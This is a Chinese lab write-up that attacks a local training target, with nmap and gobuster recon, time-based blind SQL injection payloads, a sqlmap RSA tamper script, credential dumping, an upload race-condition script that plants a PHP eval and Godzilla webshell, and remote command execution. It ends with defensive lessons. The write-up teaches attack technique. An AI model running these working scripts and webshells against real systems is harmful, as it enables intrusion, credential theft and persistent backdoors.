---
title: "内部调度网关靶场实战"
category: 计算机学习与实验
tags:
  - 实验记录
  - 网络安全
  - 靶场
  - SQL 注入
  - 文件上传
slug: gateway_security_lab
translationKey: gateway_security_lab
draft: false
---

这次记录的是一个内部调度网关的实训靶场，入口只有一个登录页面，后面串起了 RSA 请求封装、时间盲注和文件上传竞态几个环节

刚开始看到登录参数被加密，很容易把注意力都放在 RSA 上，但继续往下分析就会发现，加密只是请求的封装方式，真正需要关注的还是服务端如何处理解密后的输入

整体过程：信息收集 → 分析登录请求 → 手工验证时间盲注 → sqlmap 获取数据库信息 → 登录后台 → 验证上传竞态 → 连接 Webshell 并读取 Flag

> 本文记录本地教学靶场的实验过程，截图保留当时的结果，文中脚本整理了错误处理与结果判断，修改后的版本仅做静态与离线检查，未重新连接靶场复测

## 一、实验环境与入口探测

### 1.1 环境信息

| 设备 | 环境 | 地址 |
| --- | --- | --- |
| 攻击机与 Docker 宿主机 | Kali Linux | `192.168.153.130` |
| 目标 Web 服务 | Linux 容器，nginx + PHP-FPM + MariaDB | `http://192.168.153.130:8080` |

目标容器运行在 Kali 虚拟机内，所以这里的攻击机 IP 和 Web 入口 IP 相同，8080 是容器映射到 Kali 的端口

```text
Windows 物理主机
└── VMware Workstation / NAT 192.168.153.0/24
    └── Kali Linux 192.168.153.130（攻击机、Docker 宿主机）
        └── 目标容器 → 通过宿主机 8080 端口访问 Web
```

原始环境记录中还有 MariaDB 的 `3307 → 3306` 和 SSH 的 `2222 → 22` 映射，本次利用过程使用的是 8080 Web 入口，没有通过这两个映射端口进行验证

### 1.2 端口扫描

先用 nmap 扫描 TCP 端口，了解当前主机上有哪些服务

```bash
nmap -p- --min-rate 2000 -T4 -Pn 192.168.153.130 -oN /tmp/nmap_full.txt
```

![端口扫描仅显示 22、8834 和 13443](./photos/gateway_security_lab_1.png)

这张扫描图列出了 `22/tcp`、`8834/tcp` 和 `13443/tcp`，**没有显示 8080**，因此不能用它证明目标 Web 端口已被扫出

扫描也没有带 `-sV`，其中的服务名称不能当成版本探测结果，后续浏览器截图则能确认当时的 8080 Web 入口可以访问

### 1.3 Web 页面与目录枚举

直接打开 `http://192.168.153.130:8080`，进入内部调度认证中心的登录页面

![内部调度认证中心登录页](./photos/gateway_security_lab_2.png)

接着使用 gobuster 枚举目录

```bash
gobuster dir -u http://192.168.153.130:8080   -w /usr/share/dirb/wordlists/common.txt -t 40
```

![gobuster 目录枚举结果](./photos/gateway_security_lab_3.png)

结合目录枚举与后续页面检查，整理出下面几个值得继续看的路径

| 路径 | 观察结果 | 后续关注点 |
| --- | --- | --- |
| `/index.php` | 302 跳转到 `login.php` | 登录入口 |
| `/robots.txt` | 200 | 提示 `pem/` 路径 |
| `/pem/` | 枚举时返回 301，直接列目录受限 | 尝试访问具体文件 |
| `/uploads/` | 枚举时返回 301，直接列目录受限 | 登录后重点检查 |
| `/js/jsencrypt.min.js` | 登录页引用的脚本 | 分析前端 RSA 封装 |

访问 `robots.txt`，可以看到 `Disallow:pem/`

![robots.txt 中的 pem 路径提示](./photos/gateway_security_lab_4.png)

这里的 `Disallow` 是给爬虫看的提示，不是访问控制，是否能下载目录下的文件，还需要继续验证

## 二、登录请求分析与密钥文件

### 2.1 RSA 加密与时间戳

先在页面中尝试常见的万能密码，页面仍然返回认证失败

![登录绕过尝试返回认证失败](./photos/gateway_security_lab_5.png)

按下 `F12`，在网络面板查看提交到 `login.php` 的请求，可以看到表单发送的是 `data` 密文，而不是直接发送用户名和密码

![登录请求以 data 字段提交密文](./photos/gateway_security_lab_6.png)

再看前端代码，页面会把 `username`、`password` 和秒级时间戳 `ts` 组成 JSON，然后使用页面内置的公钥加密，最后写入隐藏字段并提交

![前端 JSON、RSA 公钥与时间戳处理逻辑](./photos/gateway_security_lab_7.png)

所以后续测试需要保持这个封装格式，不能把普通 SQL 字符串直接塞进 `data` 就期待服务端正常处理

### 2.2 访问 PEM 文件

前面发现了 RSA 公钥，也从 `robots.txt` 得到了 `pem/` 的线索，于是手工尝试访问下面这个地址

```text
http://192.168.153.130:8080/pem/public.pem
```

浏览器弹出了文件下载提示

![public.pem 下载提示](./photos/gateway_security_lab_8.png)

打开后可以看到 `BEGIN PUBLIC KEY` 标记，内容确实是公钥

![下载的 RSA 公钥文本](./photos/gateway_security_lab_9.png)

接着尝试同目录下的 `private.pem`

```text
http://192.168.153.130:8080/pem/private.pem
```

同样出现了下载提示

![private.pem 下载提示](./photos/gateway_security_lab_10.png)

这说明该路径下的文件可以被直接请求，但下载提示本身不足以证明文件是有效私钥，还要检查实际内容及其与公钥的匹配关系

**公开公钥本来就是正常的，私钥可被下载才是需要关注的问题**，后续模拟登录加密只需要公钥，不依赖私钥泄露

### 2.3 检查公私钥是否匹配

把下载的两个文件放进 Kali 的同一目录，先从私钥导出公钥，再比较内容

```bash
openssl pkey -in private.pem -pubout -out derived-public.pem
diff -w public.pem derived-public.pem
```

如果两个命令都成功，且 `diff` 没有输出，说明这两份公钥文本一致，可以确认下载的私钥与该公钥配套

这里保留的是验证方法，原始材料没有对应的执行截图，不把预期结果写成已经完成的实测结果

也可以做一次简单的加解密测试

```bash
printf 'happycat！' > plain.txt
openssl pkeyutl -encrypt -pubin -inkey public.pem   -in plain.txt -out encrypted.bin -pkeyopt rsa_padding_mode:pkcs1
openssl pkeyutl -decrypt -inkey private.pem   -in encrypted.bin -out decrypted.txt -pkeyopt rsa_padding_mode:pkcs1
cat decrypted.txt
```

如果输出原来的 `happycat！`，则说明这一组文件能够完成公钥加密与私钥解密

## 三、手工验证时间盲注

### 3.1 真假条件对照

目前还没有后端源码，先从登录功能入手，判断用户名能否影响数据库查询

测试直接在登录页面完成，让原来的 JavaScript 负责 RSA 加密和时间戳生成，保持密码不变，只修改用户名，并观察网络面板中 `login.php` 请求本身的耗时

普通用户名 `admin` 作为失败基线，截图中的请求耗时约为 **10 ms**

![普通用户名请求约 10 ms](./photos/gateway_security_lab_11.png)

再提交真条件

```sql
admin' AND IF(1=1,SLEEP(10),0)-- -
```

![真条件请求约 10.05 秒](./photos/gateway_security_lab_12.png)

该请求耗时约 **10.05 秒**，随后用假条件做对照

```sql
admin' AND IF(1=2,SLEEP(10),0)-- -
```

![假条件请求约 6 ms](./photos/gateway_security_lab_13.png)

假条件请求约 **6 ms**，三次都显示认证失败，但响应时间明显随条件变化，符合时间盲注的表现

正式判断时还应交替重复真假条件，确认延迟稳定跟随条件变化，避免把网络或服务端负载波动误当成注入结果

### 3.2 用时间差判断数据库信息

把条件换成数据库名称长度，就可以尝试推断页面没有直接回显的信息，例如下面的输入在长度为 7 时等待 10 秒

```sql
admin' AND IF(LENGTH(DATABASE())=7,SLEEP(10),0)-- -
```

`DATABASE()` 获取当前数据库名，`LENGTH()` 获取其字节长度，后续拿到的 `flag_db` 正好是 7 个 ASCII 字符

![数据库名长度测试请求约 10.05 秒](./photos/gateway_security_lab_14.png)

这张截图显示请求耗时约 **10.05 秒**，但输入框右侧被截断，无法完整读出等待参数，因此这里只把它作为长度测试的记录，上面的 `SLEEP(10)` 示例与图中耗时相符，不据截图反推完整原始输入

## 四、让 sqlmap 适配 RSA 请求

### 4.1 准备公钥与 tamper 脚本

sqlmap 默认不会自动复现网页里的 RSA 封装，这里用 tamper 脚本把生成的输入放进 JSON 的 `username` 字段，补上密码和当前时间戳，再用公钥加密为 Base64 密文

先在 Kali 准备目录，下载公钥，并检查它能被解析

```bash
mkdir -p /tmp/pem
curl -fsS --max-time 10 http://192.168.153.130:8080/pem/public.pem -o /tmp/pem/public.pem
openssl pkey -pubin -in /tmp/pem/public.pem -noout
touch /tmp/pem/__init__.py
```

将下面的内容保存为 `/tmp/pem/rsa_tamper.py`，其中使用的 Python 3 环境需要安装 `cryptography`，后面的套壳脚本还需要 `requests`

```python
#!/usr/bin/env python3
"""Reproduce the lab login envelope; fail explicitly if RSA plaintext is too long."""
import base64
import json
import time
from pathlib import Path
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding, rsa

PUB_PATH = Path(__file__).with_name("public.pem")
_PUB = serialization.load_pem_public_key(PUB_PATH.read_bytes())
if not isinstance(_PUB, rsa.RSAPublicKey):
    raise TypeError("public.pem must contain an RSA public key")
_MAX = (_PUB.key_size + 7) // 8 - 11  # RSAES-PKCS1-v1_5 limit, in bytes

def tamper(payload, **kwargs):
    if payload is None:
        return payload
    data = json.dumps(
        {"username": str(payload), "password": "x", "ts": int(time.time())},
        ensure_ascii=False, separators=(",", ":"),
    ).encode("utf-8")
    if len(data) > _MAX:
        raise ValueError(
            f"RSA plaintext too long: {len(data)} bytes, maximum {_MAX}; "
            "shorten the query instead of omitting required fields"
        )
    encrypted = _PUB.encrypt(data, padding.PKCS1v15())
    return base64.b64encode(encrypted).decode("ascii")
```

这里每次生成新的 `ts`，是为了满足登录请求的时间戳格式，不代表关闭或绕过了服务端校验，客户端与靶机也应保持时钟接近

这把 2048 位 RSA 公钥使用 PKCS#1 v1.5 加密时，单次明文上限是 **245 字节**，限制针对整个 UTF-8 JSON，而不只是 SQL 字符串，中文还可能占多个字节

整理后的版本超过长度就明确报错，不再删掉 `password`、`ts` 或退回未加密字符串，这样可以避免把格式无效的请求误判成 SQL 条件为假

目录结构应如下图，注意文件是 `__init__.py`，前后各有两个下划线

![tamper 脚本、公钥与初始化文件](./photos/gateway_security_lab_15.png)

### 4.2 识别注入点与数据库信息

使用 sqlmap 调用脚本，检测方式限定为时间盲注

```bash
sqlmap -u "http://192.168.153.130:8080/login.php"   --data="data=base" --method=POST -p data   --tamper=/tmp/pem/rsa_tamper.py   --technique=T --dbms=MySQL --batch --threads=1 --timeout=20   --time-sec=1 --no-cast \
  --banner --current-db --current-user --hostname --is-dba
```

![sqlmap 识别信息与历史会话恢复提示](./photos/gateway_security_lab_16.png)

截图中的结果如下

```text
Type: time-based blind
Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
banner: 5.5.68-MariaDB
current user: root@localhost
current database: flag_db
hostname: 91e666073877
current user is DBA: True
```

其中多项带有 `resumed`，表示 sqlmap 复用了历史会话结果，不能把这一张图描述为全部数据都在本轮重新提取

`root@localhost` 和 `is DBA: True` 对应的是数据库账户权限，不能据此认定已经取得 Linux 的 root 权限

原实验使用 `--time-sec=1`，在负载或网络波动明显的环境中需要适当调大等待时间并重新做对照；若调整后触发 RSA 长度报错，应先检查实际 JSON 长度，不要把加密失败当成没有注入

### 4.3 枚举数据库与表

列出数据库

```bash
sqlmap -u "http://192.168.153.130:8080/login.php"   --data="data=base" --method=POST -p data   --tamper=/tmp/pem/rsa_tamper.py   --technique=T --dbms=MySQL --batch --threads=1 --timeout=20   --time-sec=1 --no-cast --dbs
```

![五个数据库枚举结果](./photos/gateway_security_lab_17.png)

输出中共有 5 个库，接着查看 `flag_db` 下的表

```bash
sqlmap -u "http://192.168.153.130:8080/login.php"   --data="data=base" --method=POST -p data   --tamper=/tmp/pem/rsa_tamper.py   --technique=T --dbms=MySQL --batch --threads=1 --timeout=20   --time-sec=1 --no-cast \
  -D flag_db --tables
```

![flag_db 下的 Flag 与 users 表](./photos/gateway_security_lab_18.png)

这里找到了 `Flag` 和 `users` 两张表，表名的大小写沿用截图结果

### 4.4 读取 Flag 与登录凭据

尝试使用自定义查询读取 `Flag` 表

```bash
sqlmap -u "http://192.168.153.130:8080/login.php"   --data="data=base" --method=POST -p data   --tamper=/tmp/pem/rsa_tamper.py   --technique=T --dbms=MySQL --batch --threads=1 --timeout=20   --time-sec=1 --no-cast \
  --sql-query="SELECT * FROM flag_db.Flag"
```

![列枚举报错后返回 Flag1](./photos/gateway_security_lab_19.png)

这张图有一处很容易看漏：sqlmap 提示没有指定字段，会自行获取列名，随后又报告无法获取列数与列名，最终仍显示读取到一个值

所以不能把 `SELECT *` 解释成一定能绕过列名枚举，也不能只凭这些报错就认定原因必然是 RSA 长度限制，定位原因还需要结合实际 payload 长度与工具日志

本次截图最终返回的内容是

```text
Flag1{4ZtG6ZX5h3QMZ2B}
```

接着读取用户表中已知的两个字段

```bash
sqlmap -u "http://192.168.153.130:8080/login.php"   --data="data=base" --method=POST -p data   --tamper=/tmp/pem/rsa_tamper.py   --technique=T --dbms=MySQL --batch --threads=1 --timeout=20   --time-sec=1 --no-cast \
  --sql-query="SELECT username, password FROM flag_db.users"
```

![users 表中的实验账号](./photos/gateway_security_lab_20.png)

结果中有 `admin / GGBond@123`，这里的凭据来自 SQL 注入读取，不是密码爆破

使用这组账号密码登录，可以进入上传后台

![使用 admin 账号进入上传后台](./photos/gateway_security_lab_21.png)

## 五、文件上传与竞态验证

### 5.1 观察上传行为

登录后继续查看后台入口，原实验主要围绕 `upload.php` 展开，已有路径枚举结果不足以证明站点只有这一处攻击面

先把下面的一句话保存为 `shell.php` 尝试上传

```php
<?php @eval($_POST['c']);?>
```

页面返回 "文件类型不允许，已删除"，原记录中随后直接访问该文件返回 404，但单独的 404 仍不能替代磁盘层面的删除确认

对比普通图片与 PHP 文件上传时的请求耗时，普通图片的等待响应时间约为 **202.55 ms**，总耗时约 **210.89 ms**

![普通图片上传耗时约 210.89 ms](./photos/gateway_security_lab_22.png)

被拒绝的 PHP 上传等待响应约 **203.08 ms**，总耗时约 **210.90 ms**

![PHP 上传被拒绝且耗时约 210.90 ms](./photos/gateway_security_lab_23.png)

两次请求都在 200 ms 左右，提示上传处理中可能存在共同的等待步骤，但仅凭两张图还不能证明后端写了固定 `sleep`，更不能直接确定先落盘、后检查的源码顺序

接下来需要确认的，是上传被拒绝前，文件有没有短暂处于可访问、可执行的状态

### 5.2 用标记文件做最小验证

验证思路是后台提交一次上传，前台连续请求同名 PHP，如果它有机会执行，就让它写出一个文本标记，再读回标记内容

将下面脚本保存为 Kali 上的 `/tmp/pem/race_manual.sh`，运行前确认公钥已放在 `/tmp/pem/public.pem`，并将 `TARGET` 换成自己的靶场入口

**重复实验前应先清理靶场里的旧标记文件，或换一个新的标记文件名**，否则可能把上次留下的文件当成本轮执行证据

```bash
#!/bin/bash
# 纯 curl 手动竞态验证：不依赖任何现成脚本
set -euo pipefail
TARGET=http://192.168.153.130:8080
cd /tmp/pem || exit 1

echo "[0] 准备外层 php（一次性写文件，不用手写长内容）"
cat > race_manual.php <<'PHPEOF'
<?php
$f = __DIR__ . '/dsh_manual_marker.txt';
$marker = 'RACE_MANUAL_OK ' . date('H:i:s');
$n = file_put_contents($f, $marker);
if ($n === false || $n !== strlen($marker)) { http_response_code(500); exit('WRITE_FAILED'); }
header('Content-Type: text/plain');
echo 'RACE_MANUAL_OK';
?>
PHPEOF

echo "[1] 登录：构造 JSON -> RSA 加密 -> base64 -> POST data="
printf '{"username":"admin","password":"GGBond@123","ts":%s}' "$(date +%s)" > p.json
openssl pkeyutl -encrypt -pubin -inkey public.pem -in p.json -out ct.bin -pkeyopt rsa_padding_mode:pkcs1
CT=$(base64 -w0 ct.bin)
curl -fsS --max-time 15 -c cj.txt -X POST "$TARGET/login.php" --data-urlencode "data=$CT" -o login_resp.html

echo "[2] 确认登录会话有效："
if ! curl -fsS --max-time 10 -b cj.txt "$TARGET/upload.php" | grep "STORAGE NODE CONTROL" > /dev/null; then
  echo "!! 会话无效，停止" >&2
  exit 1
fi
echo "STORAGE NODE CONTROL"

echo "[3] 后台发上传请求，前台连续 GET 目标文件"
( curl -sS -b cj.txt \
    -F "file=@race_manual.php;filename=race_manual.php;type=application/x-php" \
    -F "upload=1" --max-time 15 \
    "$TARGET/upload.php" -o up_manual.html ) &
UP=$!
for i in $(seq 1 30); do
  resp=$(curl -sS -b cj.txt -w '|%{http_code}' --max-time 1 \
         "$TARGET/uploads/race_manual.php") || resp="CURL_FAILED"
  echo "  第$(printf '%02d' $i)次: ${resp:-<空>|?}"
done
wait $UP

echo "[4] 上传请求的最终回执："
grep -o "文件类型不允许，已删除。" up_manual.html || echo "  (未匹配到删除提示)"

echo "[5] 读回标记文件（需排除历史残留）："
curl -sS -b cj.txt --max-time 5 "$TARGET/uploads/dsh_manual_marker.txt"; echo

echo "[6] 再次访问外层文件（记录状态，不以状态码单独判断删除）："
curl -sS -b cj.txt -w '|%{http_code}\n' --max-time 5 "$TARGET/uploads/race_manual.php"
```

```bash
cd /tmp/pem
bash race_manual.sh
```

![竞态请求、标记读回与最终 403](./photos/gateway_security_lab_24.png)

这张完整截图里，30 次请求都返回 `RACE_MANUAL_OK|200`，上传最终回执显示类型不允许，随后还能读回 `RACE_MANUAL_OK 15:14:00` 标记，最后一次访问原 PHP 返回 `Access denied` 和 403

结合脚本中的 PHP 输出与标记写入逻辑，在排除旧文件残留、缓存等干扰后，这组现象支持文件在上传被拒绝前曾被执行，**最后的 403 只说明该次访问被拒绝，不能单独证明文件已经从磁盘删除**

### 5.3 将临时执行与后续连接分开

最小验证成功后，下一步是让临时 PHP 在执行时写出另一份文件，再由客户端连接这份新文件

| 文件 | 来源 | 作用 |
| --- | --- | --- |
| 外壳文件 | 上传请求提交的 PHP | 尝试在可访问窗口内执行一次 |
| 目标文件 | 外壳通过 `file_put_contents()` 写入 | 供后续客户端连接与验证 |

可以用下面的示意理解这个过程，它描述的是与现象相符的竞态模型，不是已经审计确认的 `upload.php` 源码

```text
上传文件落盘 → 文件短暂可访问 → 上传请求最终拒绝
                    ↓
             并发请求触发 PHP
                    ↓
             尝试写出另一份文件
                    ↓
             客户端连接并验证
```

新文件是否能写入、是否可访问、是否能执行，取决于目录权限、PHP 解析配置及额外清理机制，不能直接说它会 "永久存活"

这里使用 `__DIR__` 确定落点，Base64 保存目标文件的原始内容，并在检查 `file_put_contents()` 的返回值后再输出成功标记，最后仍需通过客户端连接验证

## 六、套壳写入与 Webshell 连接

### 6.1 生成目标文件

打开哥斯拉的生成窗口，按下图选择参数

![哥斯拉生成窗口参数](./photos/gateway_security_lab_25.png)

| 字段 | 值 |
| --- | --- |
| 有效载荷 | `PhpDynamicPayload` |
| 加密器 | `PHP_XOR_BASE64` |
| 密码 | `pass` |
| 密钥 | `key` |

将生成结果保存为 `godzilla_shell.php`，后面连接时使用同样的密码、密钥、载荷和加密器

![保存 godzilla_shell.php](./photos/gateway_security_lab_26.png)

### 6.2 准备套壳脚本

将下面的代码保存为 Kali 上的 `/tmp/dsh_wrap_race.py`，它沿用原实验的上传与访问流程，并补上写入结果检查、参数限制及上传线程的异常处理

`--src` 模式只确认写入回显，不把这个结果自动当成哥斯拉连接成功；公钥改为读取前面下载的 `/tmp/pem/public.pem`

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Lab wrapper race demonstration; success must be checked separately."""
import argparse
import base64
import json
import os
import re
import sys
import tempfile
import threading
import time

import requests

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding

TARGET = "http://192.168.153.130:8080"

# Use the public key downloaded from this lab, not a hard-coded key
PUBLIC_KEY_PATH = "/tmp/pem/public.pem"

# 默认目标文件：一句话，仅用于教学验证 PHP 代码执行
DEFAULT_SHELL = b'<?php @eval($_POST["c"]);?>'

def log(msg):
    print("[%s] %s" % (time.strftime("%H:%M:%S"), msg), flush=True)

# 1) 登录：构造 JSON -> RSA/PKCS1v15 加密 -> base64 -> POST data=
def login(username="admin", password="GGBond@123"):
    pub = serialization.load_pem_public_key(open(PUBLIC_KEY_PATH, "rb").read())
    plain = json.dumps(
        {"username": username, "password": password, "ts": int(time.time())},
        ensure_ascii=False,
    ).encode("utf-8")
    ct = pub.encrypt(plain, padding.PKCS1v15())
    data = base64.b64encode(ct).decode("ascii")

    s = requests.Session()
    r = s.post(TARGET + "/login.php", data={"data": data}, timeout=15)
    log("登录 HTTP=%s  cookies=%s" % (r.status_code, s.cookies.get_dict()))

    r2 = s.get(TARGET + "/upload.php", timeout=15)
    ok = r2.status_code == 200 and "STORAGE NODE CONTROL" in r2.text
    log("会话检查: %s" % ("通过" if ok else "失败（未拿到上传页）"))
    return s, ok

# 2) 生成“外壳”：上传临时外壳，在访问窗口内尝试写出另一份文件
def build_outer(shell_name, shell_content, marker):
    """把真后门内容 base64 后嵌进外壳，避免引号/换行把 PHP 撑爆。"""
    b64 = base64.b64encode(shell_content).decode("ascii")
    php = (
        "<?php\n"
        "$c = base64_decode('%s');\n"          # 真后门源码（base64）
        "$n = file_put_contents(__DIR__ . '/%s', $c);\n"
        "if ($n === false || $n !== strlen($c)) { http_response_code(500); exit('WRITE_FAILED'); }\n"  # 写入失败或不完整时返回错误
        "header('Content-Type: text/plain');\n"
        "echo '%s ' . $n;\n"           # 写入检查通过后才回显标记
        "?>\n" % (b64, shell_name, marker)
    )
    return php

# 3) 竞态：后台上传外壳，前台高频 GET 同一个 URL，尝试命中可访问窗口
def race(s, outer_name, outer_path, marker):
    box = {}
    # Each thread gets its own Session; copy only the authenticated cookies
    uploader = requests.Session()
    uploader.cookies.update(s.cookies)

    def upload():
        try:
            with open(outer_path, "rb") as fh:
                files = {"file": (outer_name, fh, "application/x-php")}
                r = uploader.post(TARGET + "/upload.php", files=files,
                                  data={"upload": "1"}, timeout=20)
            box["status"] = r.status_code
            box["body"] = r.text
        except requests.RequestException as exc:
            box["error"] = str(exc)
        finally:
            uploader.close()

    t = threading.Thread(target=upload, daemon=True)
    t.start()

    hits = 0
    first = None
    deadline = time.time() + 2.0
    while time.time() < deadline:
        try:
            g = s.get(TARGET + "/uploads/" + outer_name, timeout=0.3)
            if g.status_code == 200 and g.text.strip() == marker:
                hits += 1
                if first is None:
                    first = (g.status_code, g.text.strip())
                break
        except requests.RequestException:
            pass
        if "status" in box:      # 上传已回执，结束本轮尝试
            break
    t.join(timeout=25)
    return hits, first, box

# 4) 验证：真后门是否还在、是否能执行命令
def verify(s, shell_name):
    r = s.post(TARGET + "/uploads/" + shell_name,
               data={"c": "print(6*7);"}, timeout=10)
    log("POST c=print(6*7); -> HTTP=%s body=%r" % (r.status_code, r.text.strip()))

    r2 = s.post(TARGET + "/uploads/" + shell_name,
                data={"c": 'echo shell_exec("id");'}, timeout=10)
    log("POST c=shell_exec(id) -> HTTP=%s body=%r" % (r2.status_code, r2.text.strip()))

    alive = r.status_code == 200 and r.text.strip() == "42"
    return alive

def main():
    ap = argparse.ArgumentParser(description="套壳竞态利用（教学版）")
    ap.add_argument("--name", default="dsh_wrap_manual.php",
                    help="真后门文件名（固定、可预测）")
    ap.add_argument("--src", default=None,
                    help="要部署的后门源文件；不给则用默认一句话")
    ap.add_argument("--marker", default="WRAP_MANUAL_OK", help="命中标记")
    ap.add_argument("--outer", default=None, help="外壳保存路径")
    ap.add_argument("--dry-run", action="store_true", help="只生成外壳并打印")
    args = ap.parse_args()

    if not re.fullmatch(r"[A-Za-z0-9_]+\.php", args.name):
        ap.error("--name must be a simple PHP filename, without a path")
    if not re.fullmatch(r"[A-Za-z0-9_]+", args.marker):
        ap.error("--marker must contain only letters, digits and underscores")
    shell_content = open(args.src, "rb").read() if args.src else DEFAULT_SHELL
    log("真后门: %s  大小=%d" % (args.name, len(shell_content)))

    outer = build_outer(args.name, shell_content, args.marker)
    outer_name = "wrap_%d.php" % int(time.time() * 1000)
    outer_path = args.outer or os.path.join(tempfile.gettempdir(), outer_name)
    with open(outer_path, "w", encoding="utf-8") as fh:
        fh.write(outer)

    log("外壳已生成: %s (文件名 %s)" % (outer_path, outer_name))
    print("-" * 60)
    print(outer)
    print("-" * 60)

    if args.dry_run:
        log("dry-run：不联网，结束。")
        return 0

    s, ok = login()
    if not ok:
        log("认证失败，终止。")
        return 1

    log("开始竞态：后台上传外壳，前台连续 GET ...")
    hits, first, box = race(s, outer_name, outer_path, args.marker + " " + str(len(shell_content)))
    if hits:
        log("命中窗口！外壳执行成功: HTTP=%s body=%r" % first)
    else:
        log("未命中窗口。上传回执=%r" % (box.get("body", "")[-160:],))

    log("上传回执: %s" % ("文件类型不允许，已删除。"
                          if "文件类型不允许" in box.get("body", "")
                          else "(无删除提示)"))

    if "error" in box:
        log("上传请求异常: " + box["error"])
    if args.src:
        # A checked write proves the write completed, not that Godzilla can connect
        alive = hits > 0
        log("写入已确认；源文件的协议连接与执行能力仍需由客户端验证。"
            if alive else "未确认写入成功。")
    else:
        alive = hits > 0 and verify(s, args.name)
        log("一句话执行验证: " + ("通过" if alive else "未通过"))

    # 再次访问只记录 HTTP 状态，不据此断言磁盘文件已删除
    try:
        g = s.get(TARGET + "/uploads/" + outer_name, timeout=5)
        log("外壳再访问: HTTP=%s（删除状态需另行核实）" % g.status_code)
    except requests.RequestException as e:
        log("外壳再访问异常: %r" % e)

    return 0 if alive else 2

if __name__ == "__main__":
    sys.exit(main())
```

将 `dsh_wrap_race.py` 与生成的 `godzilla_shell.php` 放在 Kali 的 `/tmp/` 下

![Kali 中的套壳脚本和目标源文件](./photos/gateway_security_lab_27.png)

执行命令

```bash
cd /tmp
python3 dsh_wrap_race.py --src godzilla_shell.php --name dsh_godzilla.php --marker DEPLOY_OK
```

| 参数 | 含义 |
| --- | --- |
| `--src` | 要写入的源文件 |
| `--name` | 目标在 `uploads/` 下的文件名 |
| `--marker` | 外壳回显标记 |
| `--dry-run` | 只生成外壳，不发网络请求 |

原实验运行截图如下，图片保留的是修改前的脚本输出

![原始套壳脚本输出及过强的成功结论](./photos/gateway_security_lab_28.png)

其中出现了 `DEPLOY_OK 873`，但原脚本打印的是源内容长度，没有检查写入返回值，因此这条旧回显能说明外壳执行到了输出语句，**单凭它还不能确认完整写入了 873 字节**

原脚本在 `--src` 模式跳过了执行验证，却仍打印 "存活且可执行"，这句结论也过强，真正的后续证据是下面的客户端连接和命令执行结果

### 6.3 使用哥斯拉连接

添加连接，填写目标地址与生成时一致的参数

| 字段 | 值 |
| --- | --- |
| URL | `http://192.168.153.130:8080/uploads/dsh_godzilla.php` |
| 密码 | `pass` |
| 密钥 | `key` |
| 有效载荷 | `PhpDynamicPayload` |
| 加密器 | `PHP_XOR_BASE64` |
| 编码 | `UTF-8` |
| 代理类型 | `NO_PROXY` |

点击 "测试连接"，本次截图返回 `Success!`

![哥斯拉连接测试成功](./photos/gateway_security_lab_29.png)

添加后，右键对应条目，点击 "进入"

![进入已添加的连接](./photos/gateway_security_lab_30.png)

### 6.4 读取 Flag2

在命令执行页面进入根目录，列出文件并读取 `Flag2.txt`

```bash
cd /
ls
cat Flag2.txt
```

![命令执行并读取根目录 Flag2.txt](./photos/gateway_security_lab_31.png)

截图中已经显示命令执行及文件内容，得到第二个 Flag

```text
Flag2{QRpbZQPymcCt3Dc}
```

## 七、实验小结

这次比较有意思的地方，是登录参数虽然做了 RSA 加密，但解密后的用户名仍然能影响数据库查询，前端加密并没有消除 SQL 注入

上传部分也一样，页面最后返回 "已删除"，并不代表文件在此前从未暴露，判断竞态时需要把上传回执、并发访问、标记写入和后续执行结果放在一起看

对应的防护重点也比较清楚：数据库查询使用参数化语句，数据库账号按最小权限配置；私钥移出 Web 可访问目录；上传先在不可公开访问的位置完成校验，再保存到最终目录，并禁止上传目录执行 PHP

对我来说，这次还有一个需要记住的点：工具提示和脚本里打印的 "成功" 都要回头核对判断条件，拿到 HTTP 200、403，或看到一个成功标记，都不能省掉对实际结果的验证
